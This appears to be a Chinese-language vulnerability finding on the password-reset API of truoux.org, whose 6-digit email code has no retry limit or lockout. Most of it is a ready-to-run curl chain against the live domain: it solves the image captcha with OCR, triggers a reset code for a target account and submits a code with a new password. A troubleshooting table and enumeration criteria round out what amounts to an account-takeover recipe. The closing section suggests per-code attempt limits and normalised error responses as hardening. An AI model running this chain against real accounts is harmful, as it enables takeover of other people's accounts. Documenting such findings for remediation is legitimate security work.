# truoux /api/v1/account/resetpassword 6 位邮箱验证码：无尝试次数限制、无锁定

## 1. 前置
- 零凭据；只需目标账号（邮箱）明文。
- `curl -sk --noproxy '*'` 直连（走平台 mitm 代理该域响应会被改写/超时）。
- 桌面 Chrome UA；串行 ≥2s；发码会真实外发邮件，样本量控制在个位数。

## 2. 完整链路（三步，缺一不可）
```bash
H='https://www.truoux.org'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 取图形码（key 一次性）
curl -sk --noproxy '*' -A "$UA" "$H/api/v1/vcode/image" -o img.json
#   → data.key + base64 PNG（4 位数字），ddddocr 识别

# ② 用识别结果发重置码（向目标邮箱投递 6 位数字）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -X POST "$H/api/v1/vcode/reset-password" \
  -d '{"account":"<目标账号>","regionCode":"+65","method":2,"ImgCode":"<ocr>","ImgKey":"<key>"}'

# ③ 验码 + 改密
curl -sk --noproxy '*' -A "$UA" -X POST "$H/api/v1/account/resetpassword" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'Name=<目标账号>' --data-urlencode 'Password=<新口令>' \
  --data-urlencode 'ConfirmPassword=<新口令>' --data-urlencode 'RegionCode=+65' \
  --data-urlencode 'Code=<6 位码>'
```

## 3. 判据（「无限制」怎么判）
1. 在同一发码记录内连续提交 **错误** Code：服务端返回稳定的失败业务码/文案；
2. 该响应里 **没有** 剩余次数/重试倒计时字段，**没有** 429，**没有** "验证码已失效"，**没有** 账号锁定；
3. 连发若干次后仍可继续提交，且不再要求重新取图；
4. 正确 Code 与错误 Code 的响应在业务码/文案上可区分 ⇒ 该响应本身就是可枚举的 oracle；
5. 只认「控制缺失」这一层：**本轮未实际爆破出他人验证码**，定级 medium。

## 4. 常见失败原因
| 现象 | 原因 |
|---|---|
| 发码回「图形码错误」 | ImgCode/ImgKey 不匹配，或 key 已被消费 —— 必须重新取图 |
| 直接打 resetpassword 恒失败 | 必须先走 vcode/reset-password 让服务端建立发码记录 |
| 连错几发后突然全部失败 | 目标已按账号/IP 加次数限制 ⇒ 本条不成立，收手 |
| curl 000 / 超时 | 走了平台 mitm 代理，改 `--noproxy '*'` |
| 改密成功但登录不上 | 账号体系区分 RegionCode，口令与 region 必须成对 |

## 5. 影响边界
- 成立：6 位码仅 10^6 空间且无任何次数/时效外约束 ⇒ 在线枚举在理论时限内可完成；攻击者只需知道账号即可尝试接管。
- 未证明：未取得他人账号、未完成真实接管。
- 加固指向：按发码记录计数 + 5~10 次后作废并锁定一段时间；错误响应归一化。